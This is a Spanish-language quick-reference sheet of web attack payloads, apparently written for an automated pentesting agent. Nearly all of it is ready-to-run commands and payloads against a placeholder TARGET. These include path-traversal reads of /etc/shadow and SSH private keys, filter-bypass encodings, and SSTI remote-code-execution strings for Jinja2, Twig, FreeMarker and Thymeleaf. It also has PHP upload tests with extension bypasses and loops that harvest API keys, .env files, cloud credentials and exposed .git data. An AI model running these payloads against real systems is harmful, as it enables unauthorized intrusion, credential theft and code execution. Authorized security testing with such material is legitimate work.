# LFI / Path Traversal / SSTI / File Upload — Payloads de Referencia Rápida

## LFI / Path Traversal

### Detección
```bash
# Buscar parámetros sospechosos: file=, path=, page=, include=, template=, view=, doc=
# Probar path traversal con ../
curl -s "TARGET/page?file=../../../etc/passwd"
curl -s "TARGET/page?file=....//....//....//etc/passwd"
curl -s "TARGET/page?file=..%2f..%2f..%2fetc/passwd"
curl -s "TARGET/page?file=%2e%2e%2f%2e%2e%2f%2e%2e%2fetc/passwd"
```

### Payloads Linux
```
../../../etc/passwd
../../../etc/shadow
../../../etc/hosts
../../../proc/self/environ
../../../proc/self/cmdline
../../../var/log/apache2/access.log
../../../var/log/nginx/access.log
../../../home/user/.ssh/id_rsa
../../../home/user/.bash_history
```

### Payloads Windows
```
..\..\..\..\windows\win.ini
..\..\..\..\windows\system32\drivers\etc\hosts
..\..\..\..\inetpub\wwwroot\web.config
..\..\..\..\windows\system.ini
```

### Bypass de filtros
```
....//....//....//etc/passwd          # doble punto
..%252f..%252f..%252fetc/passwd       # doble URL encoding
..%c0%af..%c0%af..%c0%afetc/passwd   # UTF-8 overlong
/etc/passwd%00.jpg                    # null byte (PHP < 5.3)
php://filter/convert.base64-encode/resource=index.php  # PHP wrapper
```

### Confirmación
```bash
# Si devuelve contenido de /etc/passwd → LFI confirmado
curl -s "TARGET/page?file=../../../etc/passwd" | grep -c "root:"
# Si > 0 → CONFIRMADO
```

---

## SSTI (Server-Side Template Injection)

### Detección universal
```bash
# Inyectar expresión matemática — si se CALCULA, hay SSTI
curl -s "TARGET/page?name={{7*7}}"         # Jinja2, Twig, Nunjucks
curl -s "TARGET/page?name=${7*7}"          # FreeMarker, Velocity
curl -s "TARGET/page?name=#{7*7}"          # Thymeleaf, Ruby ERB
# Si la respuesta contiene "49" → SSTI confirmado
```

### Payloads por engine

#### Jinja2 (Python — Flask/Django)
```
{{config}}
{{config.items()}}
{{request.environ}}
{{''.__class__.__mro__[1].__subclasses__()}}
# RCE:
{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}
```

#### Twig (PHP — Symfony)
```
{{_self.env.registerUndefinedFilterCallback("system")}}{{_self.env.getFilter("id")}}
```

#### FreeMarker (Java)
```
<#assign ex="freemarker.template.utility.Execute"?new()> ${ex("id")}
```

#### Thymeleaf (Java)
```
__${T(java.lang.Runtime).getRuntime().exec("id")}__::x
```

### Kill-test SSTI
```bash
# Comparar: si {{7*7}} devuelve "49" pero {{7*8}} devuelve "56" → SSTI real
# Si ambos devuelven el payload sin resolver → solo reflejo, NO SSTI
curl -s "TARGET/page?name={{7*7}}" | grep -o "49"
curl -s "TARGET/page?name={{7*8}}" | grep -o "56"
```

---

## File Upload

### Detección
```bash
# 1. Buscar formularios de upload
curl -s TARGET | grep -i 'type="file"\|enctype="multipart"\|upload\|attach'

# 2. Subir un archivo de prueba
curl -s TARGET/upload -F "file=@/tmp/test.txt" -H "Cookie: session=ABC"
```

### Bypasses de extensión
```bash
# Crear archivo de prueba
echo '<?php echo "PWNED"; ?>' > /tmp/test.php

# Extensiones alternativas
for ext in php php3 php4 php5 phtml pht phps php7 phar; do
  cp /tmp/test.php "/tmp/test.$ext"
  curl -s TARGET/upload -F "file=@/tmp/test.$ext" -o /dev/null -w "%{http_code} $ext\n"
done

# Double extension
cp /tmp/test.php /tmp/test.php.jpg
curl -s TARGET/upload -F "file=@/tmp/test.php.jpg" -o /dev/null -w "%{http_code}\n"

# Null byte (legacy)
cp /tmp/test.php "/tmp/test.php%00.jpg"

# Content-Type bypass
curl -s TARGET/upload -F "file=@/tmp/test.php;type=image/jpeg" -o /dev/null -w "%{http_code}\n"
```

### Verificación
```bash
# Encontrar dónde se guardó
curl -s TARGET/uploads/test.php
curl -s TARGET/media/test.php
curl -s TARGET/static/uploads/test.php
# Si devuelve "PWNED" → RCE via file upload
```

---

## Secrets / Archivos sensibles

### Quick scan de secrets en JS
```bash
# Descargar todos los JS y buscar secrets
for js_url in $(curl -s TARGET | grep -oP 'src="([^"]*\.js)"' | sed 's/src="//;s/"//'); do
  echo "$js_url" | grep -q "^http" || js_url="TARGET/$js_url"
  echo "=== $js_url ==="
  curl -s "$js_url" | grep -inE \
    "(api[_-]?key|apikey|secret[_-]?key|access[_-]?key|private[_-]?key|auth[_-]?token|bearer|password|passwd|aws_|firebase|supabase|stripe|twilio|sendgrid|mailgun)" \
    | head -5
done
```

### Archivos de configuración expuestos
```bash
for path in .env .env.local .env.production .env.development \
  config.json config.yml settings.py local_settings.py \
  wp-config.php database.yml application.properties \
  .aws/credentials .docker/config.json; do
  code=$(curl -s -o /dev/null -w '%{http_code}' "TARGET/$path")
  [ "$code" = "200" ] && echo "EXPUESTO: TARGET/$path"
done
```

### .git expuesto (volcado)
```bash
# Verificar si .git está expuesto
curl -s -o /dev/null -w '%{http_code}' TARGET/.git/HEAD
# Si 200 → usar git-dumper o manual:
curl -s TARGET/.git/HEAD
curl -s TARGET/.git/config
# Si hay datos → secrets-agent con handoff
```
